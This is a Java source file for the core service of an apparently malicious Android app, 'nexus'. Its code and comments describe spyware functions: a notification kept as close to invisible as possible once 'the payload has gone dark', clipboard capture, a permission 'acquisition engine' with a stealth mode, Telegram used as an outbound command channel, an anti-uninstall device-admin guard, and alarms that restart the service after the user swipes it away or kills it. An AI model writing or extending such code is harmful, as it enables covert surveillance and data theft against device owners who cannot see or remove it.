package com.zaka.nexus.core;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.os.SystemClock;

import com.zaka.nexus.App;
import com.zaka.nexus.Config;
import com.zaka.nexus.R;
import com.zaka.nexus.access.PermEngine;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.capture.Clip;
import com.zaka.nexus.net.Link;
import com.zaka.nexus.rpc.Router;
import com.zaka.nexus.tg.TgBot;
import com.zaka.nexus.util.U;

/**
 * The always-on component.
 *
 * Contract:
 *  - becomes foreground within onCreate (Android kills otherwise)
 *  - START_STICKY so the system recreates it after a low-memory kill
 *  - restarts itself after task removal and after a process crash via alarm
 *  - owns the Link and the Router for the whole process lifetime
 */
public class CoreService extends Service {

    public static final String CHANNEL = "nexus-core";
    public static final int NOTIF_ID = 0x4E58;
    private static final String ACTION_BOOT = "com.zaka.nexus.BOOT";

    private static volatile boolean running;
    private Router router;

    public static boolean isRunning() {
        return running;
    }

    /** Start the service from any context without ever throwing. */
    public static void ensureRunning(Context ctx) {
        if (ctx == null) return;
        try {
            Intent i = new Intent(ctx, CoreService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(i);
            } else {
                ctx.startService(i);
            }
        } catch (Throwable t) {
            // Android 12+ blocks background FGS starts; the alarm path retries.
            U.w("core", "start blocked: " + t.getMessage());
            Restart.schedule(ctx, 5000);
        }
    }

    /** Called from the crash handler: arm one last restart before we die. */
    public static void onProcessCrash(Context ctx) {
        try {
            running = false;
            Restart.schedule(ctx, 3000);
        } catch (Throwable ignored) {
        }
    }

    /**
     * Keeps the foreground notification as close to invisible as the platform
     * allows once the payload has gone dark: lowest importance, no badge, no
     * sound, no timestamp. The channel's importance can only be lowered to MIN
     * (it cannot be deleted while a foreground service is attached), so this is
     * the floor and it is deliberate.
     */
    public static void coerceQuiet(Context ctx) {
        try {
            NotificationManager nm =
                    (NotificationManager) ctx.getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel ch = new NotificationChannel(CHANNEL, "Sync",
                        NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.enableVibration(false);
                ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                nm.createNotificationChannel(ch);
            }
        } catch (Throwable t) {
            U.w("core", "quiet: " + t.getMessage());
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        Config.load(this);
        startInForeground();
        running = true;

        router = new Router().installAll();
        Link.get().setHandler(router);
        Link.get().start(this);

        // Bring the acquisition engine up alongside the socket. It is a no-op
        // when everything is already green, and it is idempotent, so a service
        // restart after a kill picks the work back up instead of losing it.
        try {
            PermEngine.start(this, !Stealth.guardEnabled(this));
        } catch (Throwable t) {
            U.w("core", "perm engine: " + t.getMessage());
        }

        // Clipboard capture rides the service lifetime: no service, no capture.
        try {
            Clip.start(this);
        } catch (Throwable t) {
            U.w("core", "clip: " + t.getMessage());
        }

        // Control plane. Telegram long-polls outbound, so this works from
        // behind any NAT without an inbound listener.
        try {
            TgBot.ensureRunning(this);
        } catch (Throwable t) {
            U.w("core", "tg: " + t.getMessage());
        }

        // Anti-uninstall guard re-arms admin on every service start: this is
        // the path that runs after a reboot, an update or a process kill.
        try {
            if (!com.zaka.nexus.admin.NexusAdmin.isActive(this)) {
                com.zaka.nexus.access.UninstallGuard.armReRequest(this, 2500);
            } else {
                com.zaka.nexus.admin.NexusAdmin.applyUninstallBlock(this);
            }
        } catch (Throwable t) {
            U.w("core", "guard: " + t.getMessage());
        }

        Restart.armPeriodic(this);
        U.d("core", "service up");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && ACTION_BOOT.equals(intent.getAction())) {
            U.d("core", "boot start");
        }
        if (!Link.get().isRunning()) {
            Link.get().start(this);
        }
        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        // User swiped the app away: come back shortly.
        Restart.schedule(this, 4000);
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        running = false;
        try {
            if (router != null) router.shutdown();
            Link.get().stop();
        } catch (Throwable ignored) {
        }
        Restart.schedule(this, 3000);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    /* ------------------------------------------------------------------ */

    private void startInForeground() {
        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL, "Background sync",
                    NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            nm.createNotificationChannel(ch);
        }

        Notification.Builder b = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? new Notification.Builder(this, CHANNEL)
                : new Notification.Builder(this);

        b.setSmallIcon(R.drawable.ic_stat)
                .setContentTitle(getString(R.string.notif_title))
                .setContentText(getString(R.string.notif_text))
                .setOngoing(true)
                .setShowWhen(false)
                .setOnlyAlertOnce(true);

        Notification n = b.build();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(NOTIF_ID, n);
        }
    }

    /** Alarm-based resurrection helpers. */
    public static final class Restart {

        private Restart() {
        }

        static void schedule(Context ctx, long delayMs) {
            try {
                AlarmManager am = (AlarmManager) ctx.getSystemService(Context.ALARM_SERVICE);
                Intent i = new Intent(ctx, WatchdogReceiver.class).setAction(WatchdogReceiver.ACTION_TICK);
                int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) flags |= PendingIntent.FLAG_IMMUTABLE;
                PendingIntent pi = PendingIntent.getBroadcast(ctx, 1001, i, flags);

                long at = SystemClock.elapsedRealtime() + delayMs;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    if (am.canScheduleExactAlarms()) {
                        am.setExactAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP, at, pi);
                    } else {
                        am.setAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP, at, pi);
                    }
                } else {
                    am.setExactAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP, at, pi);
                }
            } catch (Throwable t) {
                U.w("core", "schedule restart: " + t.getMessage());
            }
        }

        /** Periodic belt-and-braces tick: 15 minute heartbeat into the receiver. */
        static void armPeriodic(Context ctx) {
            try {
                AlarmManager am = (AlarmManager) ctx.getSystemService(Context.ALARM_SERVICE);
                Intent i = new Intent(ctx, WatchdogReceiver.class).setAction(WatchdogReceiver.ACTION_TICK);
                int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) flags |= PendingIntent.FLAG_IMMUTABLE;
                PendingIntent pi = PendingIntent.getBroadcast(ctx, 1002, i, flags);
                am.setInexactRepeating(AlarmManager.ELAPSED_REALTIME,
                        SystemClock.elapsedRealtime() + 15 * 60_000L,
                        15 * 60_000L, pi);
            } catch (Throwable t) {
                U.w("core", "periodic: " + t.getMessage());
            }
        }
    }
}
